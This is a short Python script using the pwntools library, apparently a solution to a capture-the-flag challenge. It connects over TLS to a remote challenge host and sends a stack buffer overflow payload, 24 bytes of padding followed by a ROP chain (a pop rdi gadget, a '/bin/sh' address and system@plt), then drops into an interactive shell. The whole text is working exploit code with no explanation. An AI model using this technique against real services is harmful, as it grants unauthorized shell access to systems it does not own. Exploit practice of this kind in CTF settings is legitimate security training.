from pwn import *
host="kn4mu6lcuv5jzkujopn33klweu.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b'A'*(16+8)
return_address_pop_rdi=p64(0x400683)
sh_address=p64(0x601048)
system_ply_address=p64(0x400490)
payload+=return_address_pop_rdi
payload+=sh_address
payload+=system_ply_address

r.sendline(payload)
r.interactive()